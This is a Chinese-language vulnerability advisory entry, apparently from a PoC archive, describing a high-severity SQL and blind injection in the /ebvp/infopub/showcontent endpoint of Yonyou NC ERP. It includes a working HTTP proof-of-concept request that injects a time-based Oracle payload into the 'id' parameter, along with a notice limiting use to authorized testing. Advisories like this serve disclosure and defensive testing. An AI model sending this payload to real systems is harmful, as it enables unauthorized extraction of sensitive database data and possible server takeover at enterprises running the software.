---
title: 用友NC /ebvp/infopub/showcontent SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/uCeXhY1GjH-q2-92cyTh4lfobfrtt95750JAhDerL5qmBeQUsiaoCaLtIZwmpx9Xp11G36D3sF7lZ1HnuEjoi2yFloyOOuQshQ4xTg
references:
- https://gobysec.net/updates#
---

# 用友NC /ebvp/infopub/showcontent SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uCeXhY1GjH-q2-92cyTh4lfobfrtt95750JAhDerL5qmBeQUsiaoCaLtIZwmpx9Xp11G36D3sF7lZ1HnuEjoi2yFloyOOuQshQ4xTg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

用友NC（Yonyou NC）是用友网络科技股份有限公司面向大型企业集团推出的企业级 ERP 管理平台，是大型企业数字化转型的首选平台。该产品采用多层架构设计，涵盖财务管理、供应链管理、人力资源管理、资产管理等核心业务模块，支持多组织、多账簿、多币种的复杂业务场景，广泛应用于制造、能源、交通、金融等国民经济重点行业。用友NC /ebvp/infopub/showcontent 接口存在 SQL 注入漏洞，攻击者可获取数据库敏感信息，在数据库连接用户具备高权限时可能进一步获取服务器控制权限。

## PoC

```http
GET /ebvp/infopub/showcontent?id=1'+AND+1=DBMS_PIPE.RECEIVE_MESSAGE(1,5)-- HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_用友nc-ebvp-infopub-showcontent-sql-注入漏洞.http`](../../pocs/2026/2026_用友nc-ebvp-infopub-showcontent-sql-注入漏洞.http)


## 参考链接

- https://gobysec.net/updates#
